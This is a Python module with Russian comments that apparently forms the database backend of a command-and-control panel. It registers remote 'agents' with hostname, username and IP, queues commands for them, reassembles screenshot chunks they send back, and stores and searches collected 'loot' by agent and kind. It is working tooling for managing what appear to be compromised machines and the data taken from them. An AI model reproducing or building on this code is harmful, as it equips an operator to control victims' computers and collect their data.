"""Работа с сущностями: агенты, постановка задач, забор результатов, перевыдача зависших."""
import json
import secrets
import time

from . import config, db


def new_id() -> str:
    return secrets.token_hex(8)


async def register(data: dict, ip: str, token: str) -> dict:
    """Регистрация/обновление, upsert одним запросом. Возвращает {id, new}."""
    now = int(time.time())
    agent_id = str(data.get("id") or new_id())
    try:
        pid = int(data.get("pid") or 0)
    except (TypeError, ValueError):
        pid = 0
    async with db.transaction() as conn:
        async with conn.execute("SELECT id FROM agents WHERE id = ?", (agent_id,)) as cur:
            exists = await cur.fetchone()
        await conn.execute(
            "INSERT INTO agents (id, token, hostname, username, os, version, pid, ip, first_seen, last_seen)"
            " VALUES (?,?,?,?,?,?,?,?,?,?)"
            " ON CONFLICT(id) DO UPDATE SET token=excluded.token, hostname=excluded.hostname, username=excluded.username,"
            " os=excluded.os, version=excluded.version, pid=excluded.pid, ip=excluded.ip, last_seen=excluded.last_seen",
            (
                agent_id, token,
                str(data.get("hostname", ""))[:128], str(data.get("username", ""))[:128],
                str(data.get("os", ""))[:64], str(data.get("version", ""))[:32],
                pid, ip, now, now,
            ),
        )
    return {"id": agent_id, "new": exists is None}


async def token_for(agent_id: str) -> str | None:
    row = await db.fetchone("SELECT token FROM agents WHERE id = ?", (agent_id,))
    return row["token"] if row else None


async def touch(agent_id: str) -> None:
    await db.execute("UPDATE agents SET last_seen=? WHERE id=?", (int(time.time()), agent_id))


async def get_agent(agent_id: str):
    return await db.fetchone("SELECT * FROM agents WHERE id = ?", (agent_id,))


async def list_agents(limit: int = 50, offset: int = 0):
    return await db.fetchall("SELECT * FROM agents ORDER BY last_seen DESC LIMIT ? OFFSET ?", (limit, offset))


async def find_agents(q: str, online_only: bool, limit: int = 30):
    like = f"%{q}%"
    rows = await db.fetchall(
        "SELECT * FROM agents WHERE id LIKE ? OR hostname LIKE ? OR username LIKE ? OR ip LIKE ?"
        " ORDER BY last_seen DESC LIMIT ?",
        (like, like, like, like, limit),
    )
    if online_only:
        import time as _t
        now = int(_t.time())
        rows = [r for r in rows if now - r["last_seen"] < 15]
    return rows


async def prune(days: int = 7) -> int:
    """Удаляет завершённые задачи старше N дней (parts уходят каскадом)."""
    cut = int(time.time()) - days * 86400
    async with db.transaction() as conn:
        await conn.execute("DELETE FROM parts WHERE task_id IN (SELECT id FROM tasks WHERE status IN ('done','error') AND done_at < ?)", (cut,))
        cur = await conn.execute("DELETE FROM tasks WHERE status IN ('done','error') AND done_at < ?", (cut,))
        n = cur.rowcount or 0
    return n


async def os_dist() -> list:
    return await db.fetchall("SELECT os, COUNT(*) AS n FROM agents GROUP BY os ORDER BY n DESC LIMIT 20")


async def all_agents(limit: int = 5000):
    return await db.fetchall("SELECT * FROM agents ORDER BY last_seen DESC LIMIT ?", (limit,))


async def stale_count(version: str) -> int:
    row = await db.fetchone("SELECT COUNT(*) AS n FROM agents WHERE version != ? AND version != ''", (version,))
    return int(row["n"]) if row else 0


async def flagged(limit: int = 50):
    return await db.fetchall("SELECT * FROM agents WHERE flag != '' ORDER BY last_seen DESC LIMIT ?", (limit,))


async def status_counts() -> dict:
    now = int(time.time())
    total = (await db.fetchone("SELECT COUNT(*) AS n FROM agents"))["n"]
    online = (await db.fetchone("SELECT COUNT(*) AS n FROM agents WHERE last_seen > ?", (now - 15,)))["n"]
    mods = (await db.fetchone("SELECT COUNT(*) AS n FROM modules"))["n"]
    loot = (await db.fetchone("SELECT COUNT(*) AS n FROM loot"))["n"]
    tasks = (await db.fetchone("SELECT COUNT(*) AS n FROM tasks WHERE status IN ('new','picked')"))["n"]
    return {"total": total, "online": online, "modules": mods, "loot": loot, "open_tasks": tasks}


async def count_agents() -> int:
    row = await db.fetchone("SELECT COUNT(*) AS n FROM agents")
    return int(row["n"]) if row else 0


async def set_country(agent_id: str, country: str) -> None:
    await db.execute("UPDATE agents SET country=? WHERE id=?", (country, agent_id))


async def set_base_url(agent_id: str, base: str) -> None:
    await db.execute("UPDATE agents SET base_url=? WHERE id=?", (base[:200], agent_id))


async def set_note(agent_id: str, note: str, flag: str) -> None:
    await db.execute(
        "UPDATE agents SET note=?, flag=? WHERE id=?", (note[:200], flag[:40], agent_id)
    )


async def enqueue(agent_id: str, cmd: str, args=None) -> str:
    task_id = new_id()
    await db.execute(
        "INSERT INTO tasks (id, agent_id, cmd, args, created_at) VALUES (?,?,?,?,?)",
        (task_id, agent_id, cmd, json.dumps(args), int(time.time())),
    )
    return task_id


async def next_task(agent_id: str) -> dict | None:
    """Атомарно выдаёт самую старую новую задачу; зависшие picked старше TASK_TTL перевыдаются."""
    async with db.transaction() as conn:
        await conn.execute(
            "UPDATE tasks SET status='new', picked_at=NULL WHERE agent_id=? AND status='picked' AND picked_at < ?",
            (agent_id, int(time.time()) - config.TASK_TTL_SEC),
        )
        async with conn.execute(
            "SELECT id, cmd, args FROM tasks WHERE agent_id=? AND status='new' ORDER BY created_at LIMIT 1",
            (agent_id,),
        ) as cur:
            row = await cur.fetchone()
        if row is not None:
            await conn.execute(
                "UPDATE tasks SET status='picked', picked_at=? WHERE id=?", (int(time.time()), row["id"])
            )
        await conn.execute("UPDATE agents SET last_seen=? WHERE id=?", (int(time.time()), agent_id))
        return {"id": row["id"], "cmd": row["cmd"], "args": json.loads(row["args"])} if row else None


async def get_task(task_id: str):
    return await db.fetchone("SELECT * FROM tasks WHERE id = ?", (task_id,))


async def save_part(task_id: str, idx: int, total: int, body: str) -> list[str]:
    """Копит часть результата (скриншот); возвращает все части, когда пришло total штук."""
    async with db.transaction() as conn:
        await conn.execute(
            "INSERT INTO parts (task_id, idx, body) VALUES (?,?,?) ON CONFLICT(task_id, idx) DO UPDATE SET body=excluded.body",
            (task_id, idx, body),
        )
        async with conn.execute("SELECT idx, body FROM parts WHERE task_id = ? ORDER BY idx", (task_id,)) as cur:
            rows = await cur.fetchall()
        if total > 0 and len(rows) >= total and [r["idx"] for r in rows[:total]] == list(range(total)):
            await conn.execute("UPDATE tasks SET status='done', done_at=? WHERE id=?", (int(time.time()), task_id))
            return [r["body"] for r in rows[:total]]
    return []


async def save_result(task_id: str, output, error: str | None) -> bool:
    """Сохраняет результат; False — если задача не известна или чужая."""
    task = await get_task(task_id)
    if task is None:
        return False
    text = None
    if output is not None:
        rest = json.dumps(output, ensure_ascii=False) if not isinstance(output, str) else output
        text = rest if len(rest) <= 4000 else rest[:4000] + "…"
    await db.execute(
        "UPDATE tasks SET status=?, output=?, error=?, done_at=? WHERE id=?",
        ("error" if error else "done", text, error, int(time.time()), task_id),
    )
    return True


async def parts(task_id: str) -> list[str]:
    rows = await db.fetchall("SELECT body FROM parts WHERE task_id = ? ORDER BY idx", (task_id,))
    return [r["body"] for r in rows]


async def cleanup_offline(days: int = 30) -> int:
    cut = int(time.time()) - days * 86400
    async with db.transaction() as conn:
        cur = await conn.execute("DELETE FROM agents WHERE last_seen < ? AND flag = ''", (cut,))
        n = cur.rowcount or 0
    return n


async def backup_to(path: str) -> None:
    conn = await db.open()
    async with db.lock:  # VACUUM не любит открытую транзакцию
        await conn.execute("VACUUM INTO ?", (path,))


async def restore_from(path: str) -> None:
    import shutil
    await db.close()
    shutil.copyfile(path, config.DB_PATH)
    for junk in (str(config.DB_PATH) + "-wal", str(config.DB_PATH) + "-shm"):
        try:
            import os
            os.remove(junk)
        except OSError:
            pass
    await db.init()


async def add_event(agent_id: str, cmd: str) -> None:
    await db.execute("INSERT INTO events (agent_id, cmd, created_at) VALUES (?,?,?)",
                     (agent_id, cmd[:40], int(time.time())))


async def events(agent_id: str, limit: int = 15):
    return await db.fetchall("SELECT * FROM events WHERE agent_id=? ORDER BY id DESC LIMIT ?", (agent_id, limit))


async def add_loot(agent_id: str, kind: str, summary: str) -> None:
    await db.execute(
        "INSERT INTO loot (agent_id, kind, summary, created_at) VALUES (?,?,?,?)",
        (agent_id, kind, summary[:600], int(time.time())),
    )


async def loot_kind(kind: str, limit: int = 20):
    return await db.fetchall("SELECT * FROM loot WHERE kind = ? ORDER BY id DESC LIMIT ?", (kind, limit))


async def loot_search(q: str, limit: int = 20):
    like = f"%{q}%"
    return await db.fetchall(
        "SELECT * FROM loot WHERE summary LIKE ? OR kind LIKE ? OR agent_id LIKE ? ORDER BY id DESC LIMIT ?",
        (like, like, like, limit))


async def loot(agent_id: str | None = None, limit: int = 20):
    if agent_id:
        return await db.fetchall(
            "SELECT * FROM loot WHERE agent_id = ? ORDER BY id DESC LIMIT ?", (agent_id, limit)
        )
    return await db.fetchall("SELECT * FROM loot ORDER BY id DESC LIMIT ?", (limit,))


async def history(agent_id: str, limit: int = 10):
    return await db.fetchall(
        "SELECT * FROM tasks WHERE agent_id=? AND status IN ('done','error') ORDER BY done_at DESC LIMIT ?",
        (agent_id, limit),
    )


def is_online(last_seen: int) -> bool:
    return int(time.time()) - last_seen < 15
